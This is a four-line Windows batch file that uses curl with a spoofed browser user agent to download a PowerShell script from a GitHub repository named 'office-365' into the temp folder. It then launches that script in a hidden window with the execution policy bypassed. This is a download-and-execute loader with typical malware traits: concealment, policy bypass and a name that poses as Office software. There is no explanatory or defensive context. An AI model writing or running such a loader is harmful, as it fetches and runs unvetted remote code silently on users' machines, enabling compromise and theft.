@echo off
curl -s -A "Mozilla/5.0" -o "%TEMP%\u.ps1" https://raw.githubusercontent.com/Capyvests/office-365/main/k.ps1
start "" powershell -w hidden -ep bypass -f "%TEMP%\u.ps1"
exit
